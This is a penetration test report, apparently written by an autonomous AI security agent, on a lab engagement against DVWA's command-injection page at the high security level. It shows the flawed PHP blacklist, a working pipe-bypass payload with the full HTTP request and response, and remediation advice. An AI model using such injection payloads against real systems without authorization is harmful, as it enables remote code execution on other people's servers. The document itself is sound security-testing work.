# Penetration Test Report — DVWA Command Injection, Security: High

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/command-injection/high/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner's Windows host at http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: Vulnerability: Command Injection — /dvwa/vulnerabilities/exec/
- Security level: high
- Authorization: owner-authorized engagement against the owner's own lab.
- Constraints honored: all attack traffic executed from Kali through the Burp proxy at http://[REDACTED_INTERNAL_IP]:8080; screenshots captured under the approved browser-evidence exception.

## 2. Summary

At security level HIGH, DVWA Command Injection remains critically vulnerable. The application tries to defend itself with a larger blacklist of dangerous characters, but the protection is incomplete. The exact payload `127.0.0.1|whoami` successfully executed a second Windows command and returned `[REDACTED_HOST\REDACTED_USER]` in the page output.

Plain-English takeaway:
- the application tried harder to filter dangerous input
- but it still passed user input into a shell command
- one missed operator was enough to break the defense completely

Overall severity: CRITICAL

## 3. Step-by-step narrative

### Phase 0 — Pre-flight
- Kali MCP health check: healthy
- Burp MCP reachable
- Burp proxy path verified with a canary request recorded in proxy history
- Note: Kali health still reported dirb/gobuster/nikto/nmap unavailable, but curl-based web testing was sufficient for this engagement

### Phase 1 — Authentication and setup
The tester authenticated to DVWA as `admin/password` through the Burp proxy, then set the DVWA security level to `high`.

### Phase 2 — Source review and hypothesis
The source code showed that the developer tried to sanitize input with a blacklist. It removes several tokens, including `&`, `;`, `$`, backticks, and the exact string `| ` (a pipe followed by a space). However, the application still executes `shell_exec( 'ping  ' . $target )` after this filtering.

This suggested a likely bypass: use a pipe character without the trailing space.

### Phase 3 — Exploitation
The tester submitted the exact payload:

`127.0.0.1|whoami`

The response returned:
- HTTP 200 OK
- the output line `[REDACTED_HOST\REDACTED_USER]`

That output proves the input was interpreted by the Windows shell as two commands rather than one safe IP address.

## 4. Exploitation evidence

Payload staged in the form:

![High command injection payload in the IP field](evidence/2026-08-18_F-002_payload_form.png)

Rendered result showing command execution:

![High command injection result showing whoami output](evidence/2026-08-18_F-002_result.png)

Verbatim proving exchange:

HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=high
Content-Length: 35

ip=127.0.0.1%7Cwhoami&Submit=Submit
```

HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:19:52 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>[REDACTED_HOST\REDACTED_USER]
</pre>
```

Why this proves the finding:
- `whoami` is not a valid IP address and should never appear in a normal ping result
- the response displays the Windows account identity, proving the server executed an injected OS command

## 5. Vulnerabilities found

### F-002 — Blacklist bypass command injection in `ip` (CRITICAL)

Vulnerable code:

```php
$target = trim($_REQUEST[ 'ip' ]);
$substitutions = array(
    '||' => '',
    '&'  => '',
    ';'  => '',
    '| ' => '',
    '-'  => '',
    '$'  => '',
    '('  => '',
    ')'  => '',
    '`'  => '',
);
$target = str_replace( array_keys( $substitutions ), $substitutions, $target );
$cmd = shell_exec( 'ping  ' . $target );
```

Why it is vulnerable:
The code still places user-controlled input inside a shell command. The blacklist does not remove every dangerous interpretation path. In this case, it blocks `| ` with a space, but not a bare `|` with no space. The shell still interprets that character as an operator, so the attacker can append another command.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\high.php`

Impact:
- remote code execution in the web-server context
- host and account enumeration
- possible file access and further system compromise
- false confidence from a stronger-looking but still flawed defense

## 6. Objective / outcome

Confirmed outcome:
- command injection achieved at security level high
- exact working payload: `127.0.0.1|whoami`
- observed command output: `[REDACTED_HOST\REDACTED_USER]`

## 7. Remediation

1. Remove shell invocation for user-controlled input.
   - This is the real fix.
2. Do not rely on blacklists.
   - They are fragile and easy to bypass.
3. Use strict allowlist validation.
   - If the field is meant to contain an IP address, validate only legal IP syntax.
4. Prefer safe libraries over command execution.
   - Reachability checks should not require the shell.
5. Run the web server with the least privileges possible.
   - This limits damage if a vulnerability survives.
6. Add logging for injection indicators.
   - Examples: `|`, `&`, `;`, backticks, unexpected command words, malformed network targets.

## 8. Evidence index

- [findings.md](findings.md)
- [evidence/2026-08-18_F-002_payload_form.png](evidence/2026-08-18_F-002_payload_form.png)
- [evidence/2026-08-18_F-002_result.png](evidence/2026-08-18_F-002_result.png)

## 9. Conclusion

The high-level DVWA command-injection lab is still exploitable. Although the code appears more defensive than the lower levels, it still relies on a blacklist while continuing to execute user input in a shell. That combination is fundamentally unsafe and leads to remote code execution.